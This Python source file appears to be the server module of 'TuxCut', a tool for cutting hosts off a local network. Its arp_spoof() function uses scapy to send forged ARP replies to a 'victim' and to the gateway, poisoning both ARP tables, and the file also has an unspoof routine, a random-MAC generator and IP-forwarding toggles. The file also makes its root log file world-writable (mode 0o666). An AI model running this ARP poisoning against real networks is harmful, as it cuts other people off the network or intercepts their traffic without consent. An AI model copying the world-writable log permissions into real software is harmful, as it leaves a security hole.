import os
from pathlib import Path
import sys
import subprocess as sp
import logging
import random
import re
from scapy.all import *
import netifaces

LOG_DIR = '/var/log/tuxcut'
log_file = None
try:
    if not os.path.isdir(LOG_DIR):
        os.makedirs(LOG_DIR, exist_ok=True)
    log_file = os.path.join(LOG_DIR, 'tuxcut.log')
    server_log = Path(log_file)
    server_log.touch(exist_ok=True)
    server_log.chmod(0o666)
except Exception:
    # Fallback to local or temporary directory if permission denied
    fallback_dir = os.path.expanduser('~/.tuxcut')
    os.makedirs(fallback_dir, exist_ok=True)
    log_file = os.path.join(fallback_dir, 'tuxcutd.log')

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger('tuxcut-server')
if log_file:
    handler = logging.FileHandler(log_file)
    formatter = logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s')
    handler.setFormatter(formatter)
    logger.addHandler(handler)

IP_REGEX = re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
MAC_REGEX = re.compile(r'^([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})$')
IFACE_REGEX = re.compile(r'^[a-zA-Z0-9_\-\.]+$')


def is_valid_ip(ip):
    if not ip or not isinstance(ip, str) or not IP_REGEX.match(ip):
        return False
    parts = ip.split('.')
    return all(0 <= int(p) <= 255 for p in parts)


def is_valid_mac(mac):
    if not mac or not isinstance(mac, str):
        return False
    return bool(MAC_REGEX.match(mac))


def is_valid_iface(iface):
    if not iface or not isinstance(iface, str):
        return False
    return bool(IFACE_REGEX.match(iface))


def get_hostname(ip):
    """
    use nslookup from dnsutils package to get hostname for an ip
    """
    if not is_valid_ip(ip):
        return ''
    try:
        ans = sp.run(['nslookup', ip], stdout=sp.PIPE, stderr=sp.PIPE, timeout=2, text=True)
        for line in ans.stdout.splitlines():
            if 'name = ' in line:
                return line.split(' ')[-1].strip('.\n')
    except Exception as e:
        logger.error("Failed to resolve hostname for %s: %s", ip, e)
    return ''


def get_default_gw():
    """
    Get the default gw ip address with the iface
    """
    gw = dict()
    gateways = netifaces.gateways()
    if 'default' in gateways and netifaces.AF_INET in gateways['default']:
        default_gw = gateways['default'][netifaces.AF_INET]
        gw_ip = default_gw[0]
        gw_iface = default_gw[1]
        gw_mac = ''

        # send arp packet to gw to get the MAC Address of the router
        try:
            results, unanswered = sr(ARP(op=ARP.who_has, psrc='8.8.8.8', pdst=gw_ip), timeout=2, verbose=False)
            if results:
                for sent, received in results:
                    if received.psrc == gw_ip:
                        gw_mac = received.hwsrc
                        break

            gw['ip'] = gw_ip
            gw['mac'] = gw_mac
            gw['hostname'] = get_hostname(gw_ip)
            gw['iface'] = gw_iface

            logger.info('gw successfully retrieved')
        except Exception as e:
            logger.error("Failed to retrieve default gateway: %s", e, exc_info=True)

    return gw


def get_my(iface):
    """
    find the IP and MAC addresses for the given interface
    """
    my = dict()
    try:
        my_ip = get_if_addr(iface)
        my['ip'] = my_ip
        my['mac'] = get_if_hwaddr(iface)
        my['hostname'] = get_hostname(my_ip)
        logger.info('My info successfully retrieved')
    except Exception as e:
        logger.error("Failed to get interface details for %s: %s", iface, e, exc_info=True)
    return my


def enable_ip_forward():
    try:
        sp.run(['sysctl', '-w', 'net.ipv4.ip_forward=1'], stdout=sp.PIPE, stderr=sp.PIPE, check=True)
        logger.info('IP forward Enabled')
    except Exception as e:
        logger.error("Failed to enable IP forward: %s", e)


def disable_ip_forward():
    try:
        sp.run(['sysctl', '-w', 'net.ipv4.ip_forward=0'], stdout=sp.PIPE, stderr=sp.PIPE, check=True)
        logger.info('IP Forward Disabled')
    except Exception as e:
        logger.error("Failed to disable IP forward: %s", e)


def arp_spoof(victim):
    gw = get_default_gw()
    if not gw or 'iface' not in gw or not gw.get('ip') or not gw.get('mac'):
        logger.warning('Cannot spoof: gateway information incomplete')
        return

    my = get_my(gw['iface'])
    if not my.get('mac'):
        logger.warning('Cannot spoof: local MAC address missing')
        return

    logger.info('attacking host {}'.format(victim.get('ip')))

    # Cheat the victim
    to_victim = ARP()
    to_victim.op = 2    # make packet 'is-at'
    to_victim.psrc = gw['ip']
    to_victim.hwsrc = my['mac']
    to_victim.pdst = victim['ip']
    to_victim.hwdst = victim['mac']

    # Cheat the gateway
    to_gw = ARP()
    to_gw.op = 2  # make packet 'is-at'
    to_gw.psrc = victim['ip']
    to_gw.hwsrc = my['mac']
    to_gw.pdst = gw['ip']
    to_gw.hwdst = gw['mac']
    try:
        send(to_victim, count=5, verbose=False)
        send(to_gw, count=5, verbose=False)
        logger.info('Done Spoofing host %s', victim.get('ip'))
    except Exception as e:
        logger.error("Error spoofing host %s: %s", victim.get('ip'), e, exc_info=True)


def arp_unspoof(victim):
    gw = get_default_gw()
    if not gw or not gw.get('ip') or not gw.get('mac'):
        logger.warning('Cannot unspoof: gateway information incomplete')
        return

    logger.info('resuming host {}'.format(victim.get('ip')))
    # Fix the victim arp table
    to_victim = ARP()
    to_victim.op = 2  # make packet 'is-at'
    to_victim.psrc = gw['ip']
    to_victim.hwsrc = gw['mac']
    to_victim.pdst = victim['ip']
    to_victim.hwdst = victim['mac']

    # Fix the gateway arp table
    to_gw = ARP()
    to_gw.op = 2  # make packet 'is-at'
    to_gw.psrc = victim['ip']
    to_gw.hwsrc = victim['mac']
    to_gw.pdst = gw['ip']
    to_gw.hwdst = gw['mac']

    try:
        send(to_victim, count=10, verbose=False)
        send(to_gw, count=10, verbose=False)
        logger.info('Done Resuming host %s', victim.get('ip'))
    except Exception as e:
        logger.error("Error resuming host %s: %s", victim.get('ip'), e, exc_info=True)


def generate_mac():
    return ':'.join(map(lambda x: "%02x" % x, [
        0x00,
        random.randint(0x00, 0x7f),
        random.randint(0x00, 0x7f),
        random.randint(0x00, 0x7f),
        random.randint(0x00, 0xff),
        random.randint(0x00, 0xff)
    ]))
